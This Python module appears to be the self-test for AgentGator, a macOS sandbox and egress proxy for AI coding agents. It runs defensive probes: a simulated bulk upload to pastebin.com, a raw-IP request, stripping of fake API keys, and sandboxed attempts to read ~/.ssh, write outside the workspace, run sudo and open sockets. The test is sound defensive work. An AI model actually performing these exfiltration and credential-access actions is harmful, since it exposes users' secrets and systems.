"""Threat self-test: proves policy enforcement, env stripping, and seatbelt
kernel probes. Prints a PASS/FAIL/SKIP table; exits non-zero on any failure
that is not a graceful skip (e.g. nested sandbox)."""
from __future__ import annotations

import http.client
import json
import os
import subprocess
import sys
import tempfile
import time
from dataclasses import dataclass, field

from agentgator.policy import Policy
from agentgator.proxy import EgressProxy
from agentgator.sandbox import build_sbpl, build_wrapper_env, sandbox_exec_available

PASS, FAIL, SKIP = "PASS", "FAIL", "SKIP"


@dataclass
class ProbeResult:
    name: str
    status: str
    detail: str = ""


@dataclass
class VerifyReport:
    probes: list[ProbeResult] = field(default_factory=list)

    @property
    def ok(self) -> bool:
        return all(p.status != FAIL for p in self.probes)

    def table(self) -> str:
        width = max((len(p.name) for p in self.probes), default=10)
        lines = [f"{'PROBE'.ljust(width)}  {'STATUS':<6}  DETAIL"]
        for p in self.probes:
            lines.append(f"{p.name.ljust(width)}  {p.status:<6}  {p.detail}")
        return "\n".join(lines)


# --------------------------------------------------------------------- proxies
def _probe_proxy_blocks_exfil(report: VerifyReport) -> None:
    """Exfil domain + raw IP must be DENIED by a live proxy with HIGH/CRITICAL risk."""
    tmp = tempfile.NamedTemporaryFile("r", suffix=".jsonl", delete=False)
    tmp.close()
    policy = Policy(mode="allowlist", allow_domains=["pypi.org"])
    proxy = EgressProxy(policy, log_path=tmp.name, always_allow_localhost=False)
    try:
        port = proxy.start()

        def request(method: str, url: str, body: bytes | None = None):
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
            try:
                conn.request(method, url, body=body)
                resp = conn.getresponse()
                resp.read()
                return resp.status
            finally:
                conn.close()

        # pastebin exfil with a >100KB body (sink + upload asymmetry)
        status = request("POST", "http://pastebin.com/api", b"x" * 150_000)
        # raw IP on a non-standard port
        status_ip = request("GET", "http://8.8.8.8:8443/")

        deadline = time.time() + 5
        entries: list[dict] = []
        while time.time() < deadline:
            with open(tmp.name, encoding="utf-8") as fh:
                entries = [json.loads(line) for line in fh if line.strip()]
            if len(entries) >= 2:
                break
            time.sleep(0.05)

        if status != 403 or status_ip != 403:
            report.probes.append(ProbeResult("proxy_blocks_exfil", FAIL,
                                             f"statuses pastebin={status} ip={status_ip}"))
            return
        by_host = {e.get("host"): e for e in entries}
        exfil = by_host.get("pastebin.com", {})
        ip = by_host.get("8.8.8.8", {})
        levels = {exfil.get("risk_level"), ip.get("risk_level")}
        if "HIGH" in levels or "CRITICAL" in levels:
            report.probes.append(ProbeResult(
                "proxy_blocks_exfil", PASS,
                f"403 denied; risk pastebin={exfil.get('risk_level')}({exfil.get('risk_score')}) "
                f"ip={ip.get('risk_level')}({ip.get('risk_score')})"))
        else:
            report.probes.append(ProbeResult("proxy_blocks_exfil", FAIL, f"risk too low: {levels}"))
    except Exception as exc:  # noqa: BLE001 — a probe crash is a FAIL, not a raise
        report.probes.append(ProbeResult("proxy_blocks_exfil", FAIL, f"{exc.__class__.__name__}: {exc}"))
    finally:
        proxy.stop()
        os.unlink(tmp.name)


def _probe_env_stripping(report: VerifyReport) -> None:
    fake = {
        "OPENAI_API_KEY": "sk-fake", "AWS_SECRET_ACCESS_KEY": "fake",
        "GITHUB_TOKEN": "ghp_fake", "GH_TOKEN": "ghp_fake2",
        "AWS_ACCESS_KEY_ID": "AKIAFAKE", "PATH": "/usr/bin", "HOME": "/tmp",
    }
    env = build_wrapper_env(Policy(strip_env=True), base=fake, proxy_port=9999)
    leaked = [k for k in ("OPENAI_API_KEY", "AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN",
                          "GH_TOKEN", "AWS_ACCESS_KEY_ID") if k in env]
    if leaked or "PATH" not in env or env.get("HTTP_PROXY") != "http://127.0.0.1:9999":
        report.probes.append(ProbeResult("env_key_stripping", FAIL, f"leaked={leaked}"))
    else:
        report.probes.append(ProbeResult("env_key_stripping", PASS,
                                         "secrets removed; PATH/HOME kept; proxy wired"))


# ------------------------------------------------------------------ kernel probes
def _kernel_probe(report: VerifyReport, name: str, argv: list[str], *,
                  expect_blocked: bool, profile: str, cwd: str) -> None:
    """Run argv under the generated profile; PASS when the expected outcome holds.

    A sandbox-exec compile/apply failure (rc=65, or sandbox-exec's own
    diagnostics on stderr) is ALWAYS a FAIL — it must never masquerade as a
    successful block for expect_blocked probes. An execvp() failure means the
    sandbox itself denied the exec, which is a normal (blocked) outcome.

    A signal crash (returncode < 0, e.g. -6 SIGABRT from a dyld/libc abort)
    is NEVER a valid block: on expect_blocked probes it is a FAIL, because a
    crashed process was not cleanly denied — the sandbox itself broke. Only a
    normal non-zero exit (rc > 0, and not a sandbox-exec error) counts as a
    legitimate block.
    """
    try:
        # NOTE: macOS sandbox-exec takes no "--" separator.
        proc = subprocess.run(["sandbox-exec", "-p", profile] + argv,
                              capture_output=True, timeout=20, cwd=cwd)
        stderr_text = proc.stderr.decode("utf-8", "replace").strip() if proc.stderr else ""
        sandbox_error = (proc.returncode == 65
                         or ("sandbox-exec:" in stderr_text and "execvp" not in stderr_text))
        crashed = proc.returncode < 0  # killed by a signal (e.g. -6 SIGABRT)
        detail = f"rc={proc.returncode}" + (f" err={stderr_text[:120]}" if stderr_text else "")
        if sandbox_error:
            report.probes.append(ProbeResult(name, FAIL, f"sandbox-exec error: {detail}"))
        elif crashed:
            # A signal crash is not enforcement: FAIL even when a block was
            # expected, since dyld/libc aborting is a broken sandbox, not a
            # clean deny.
            report.probes.append(
                ProbeResult(name, FAIL, f"signal crash (not a valid block): {detail}"))
        else:
            blocked = proc.returncode != 0
            ok = blocked if expect_blocked else not blocked
            report.probes.append(ProbeResult(name, PASS if ok else FAIL, detail))
    except subprocess.TimeoutExpired:
        # a denied network connect often just times out; treat timeout as blocked
        report.probes.append(ProbeResult(name, PASS if expect_blocked else FAIL, "timeout"))
    except OSError as exc:
        report.probes.append(ProbeResult(name, FAIL, f"spawn error: {exc}"))


def _probe_seatbelt(report: VerifyReport, policy: Policy) -> None:
    available, why = sandbox_exec_available()
    if not available:
        for name in ("kernel_read_deny", "kernel_write_deny", "kernel_exec_deny",
                     "kernel_sudo_deny", "kernel_network_deny"):
            report.probes.append(ProbeResult(name, SKIP, f"nested sandbox ({why})"))
        return

    work = tempfile.mkdtemp(prefix="agentgator-verify-work-")
    scratch = tempfile.mkdtemp(prefix="agentgator-verify-scratch-")
    agent_dir = tempfile.mkdtemp(prefix="agentgator-verify-agent-")
    try:
        profile = build_sbpl(policy, work, scratch, agent_dir, proxy_port=None)
        home = os.path.expanduser("~")

        # positive controls first (prove the sandbox itself works)
        _kernel_probe(report, "kernel_control_read", ["/bin/ls", work],
                      expect_blocked=False, profile=profile, cwd=work)

        sensitive = os.path.join(home, ".ssh")
        target = sensitive if os.path.isdir(sensitive) else "/Applications"
        _kernel_probe(report, "kernel_read_deny", ["/bin/ls", target],
                      expect_blocked=True, profile=profile, cwd=work)

        outside = os.path.join(os.path.dirname(work), "agentgator-verify-outside.txt")
        _kernel_probe(report, "kernel_write_deny", ["/usr/bin/touch", outside],
                      expect_blocked=True, profile=profile, cwd=work)

        _kernel_probe(report, "kernel_exec_deny", ["/usr/bin/osascript", "-e", "return 1"],
                      expect_blocked=True, profile=profile, cwd=work)

        _kernel_probe(report, "kernel_sudo_deny", ["/usr/bin/sudo", "-n", "true"],
                      expect_blocked=True, profile=profile, cwd=work)

        script = ("import socket;s=socket.socket();s.settimeout(3);"
                  "s.connect(('1.1.1.1',80))")
        _kernel_probe(report, "kernel_network_deny",
                      [sys.executable, "-c", script],
                      expect_blocked=True, profile=profile, cwd=work)
        if os.path.exists(outside):
            os.unlink(outside)
    finally:
        for d in (work, scratch, agent_dir):
            subprocess.run(["/bin/rm", "-rf", d], capture_output=True)


def run_verify(policy: Policy | None = None) -> VerifyReport:
    report = VerifyReport()
    if policy is None:
        policy = Policy(mode="allowlist", allow_domains=["pypi.org"])
    _probe_proxy_blocks_exfil(report)
    _probe_env_stripping(report)
    _probe_seatbelt(report, policy)
    return report


def main(argv: list[str] | None = None) -> int:
    import argparse

    parser = argparse.ArgumentParser(prog="agentgator verify",
                                     description="AgentGator threat self-test")
    parser.add_argument("--policy", help="path to agentgator.toml policy file")
    parser.add_argument("--preset", action="append", default=[], help="preset to compose")
    args = parser.parse_args(argv)

    if args.policy:
        policy = Policy.from_toml_file(args.policy)
    elif args.preset:
        from agentgator.presets import compose_presets
        policy = compose_presets(args.preset)
    else:
        policy = Policy(mode="allowlist", allow_domains=["pypi.org"])

    report = run_verify(policy)
    print(report.table())
    fails = sum(1 for p in report.probes if p.status == FAIL)
    skips = sum(1 for p in report.probes if p.status == SKIP)
    print(f"\n{len(report.probes) - fails - skips} passed, {fails} failed, {skips} skipped")
    return 1 if fails else 0


if __name__ == "__main__":
    raise SystemExit(main())